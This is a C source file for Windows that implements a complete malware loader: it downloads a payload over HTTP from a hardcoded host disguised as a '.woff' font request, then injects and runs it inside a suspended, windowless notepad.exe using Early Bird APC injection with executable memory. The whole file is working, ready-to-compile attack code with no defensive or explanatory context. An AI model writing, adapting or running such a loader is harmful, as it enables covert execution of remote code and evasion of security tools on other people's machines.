#include <windows.h>
#include <winhttp.h>

#pragma comment(lib, "winhttp.lib")

// ==================== DOWNLOADER FUNCTION ====================
// Downloads payload from server, returns allocated memory with payload
// Caller must free with VirtualFree()
LPVOID DownloadPayload(SIZE_T* pSize) {
    HINTERNET hSession = NULL, hConnect = NULL, hRequest = NULL;
    LPVOID pPayload = NULL;
    DWORD dwSize = 0, dwRead = 0, dwTotal = 0;
    
    // Initialize WinHTTP
    hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, 
                          NULL, NULL, 0);
    if (!hSession) return NULL;
    
    WinHttpSetTimeouts(hSession, 30000, 30000, 30000, 30000);
    
    // Connect to server (hardcoded for example)
    hConnect = WinHttpConnect(hSession, L"192.168.56.1", 8080, 0);
    if (!hConnect) goto cleanup;
    
    hRequest = WinHttpOpenRequest(hConnect, L"GET", L"/test.woff", NULL, 
                                 NULL, NULL, 0);
    if (!hRequest) goto cleanup;
    
    // Send request
    if (!WinHttpSendRequest(hRequest, NULL, 0, NULL, 0, 0, 0)) goto cleanup;
    if (!WinHttpReceiveResponse(hRequest, NULL)) goto cleanup;
    
    // Read 4-byte size prefix (--prepend-size flag)
    if (!WinHttpReadData(hRequest, (LPBYTE)&dwSize, 4, &dwRead) || dwRead != 4) goto cleanup;
    
    // Allocate memory for payload
    pPayload = VirtualAlloc(NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pPayload) goto cleanup;
    
    // Download in chunks (64KB each)
    while (dwTotal < dwSize) {
        DWORD dwToRead = min(65536, dwSize - dwTotal);
        if (!WinHttpReadData(hRequest, (LPBYTE)pPayload + dwTotal, dwToRead, &dwRead)) break;
        dwTotal += dwRead;
    }
    
    // Verify complete download
    if (dwTotal != dwSize) {
        VirtualFree(pPayload, 0, MEM_RELEASE);
        pPayload = NULL;
        goto cleanup;
    }
    
    // Return size to caller
    if (pSize) *pSize = dwSize;
    
cleanup:
    if (hRequest) WinHttpCloseHandle(hRequest);
    if (hConnect) WinHttpCloseHandle(hConnect);
    if (hSession) WinHttpCloseHandle(hSession);
    
    return pPayload;
}

// ==================== LOADER FUNCTION ====================
// Early Bird APC execution method
// Returns TRUE on success, FALSE on failure
BOOL Loader_EarlyBird(LPVOID pPayload, SIZE_T szPayload) {
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = {0};
    
    // Create a suspended legitimate process
    if (!CreateProcessA(
        "C:\\Windows\\System32\\notepad.exe",  // Target process
        NULL, NULL, NULL, FALSE,
        CREATE_SUSPENDED | CREATE_NO_WINDOW,   // Suspended, no window
        NULL, NULL, &si, &pi)) {
        return FALSE;
    }
    
    // Allocate memory in target process
    LPVOID pRemoteMem = VirtualAllocEx(pi.hProcess, NULL, szPayload,
                                      MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!pRemoteMem) {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    
    // Write payload to target process
    if (!WriteProcessMemory(pi.hProcess, pRemoteMem, pPayload, szPayload, NULL)) {
        VirtualFreeEx(pi.hProcess, pRemoteMem, 0, MEM_RELEASE);
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    
    // Queue APC to execute payload
    QueueUserAPC((PAPCFUNC)pRemoteMem, pi.hThread, (ULONG_PTR)pRemoteMem);
    
    // Resume thread
    ResumeThread(pi.hThread);
    
    // Cleanup handles
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    
    return TRUE;
}

// ==================== MAIN ====================
int main() {
    SIZE_T szPayload = 0;
    
    // Step 1: Download payload
    LPVOID pPayload = DownloadPayload(&szPayload);
    if (!pPayload) return 1;
    
    
    // Step 2: Execute with chosen loader
    Loader_EarlyBird(pPayload, szPayload);
    
    // Step 3: Cleanup
    VirtualFree(pPayload, 0, MEM_RELEASE);
    
    return 0;
}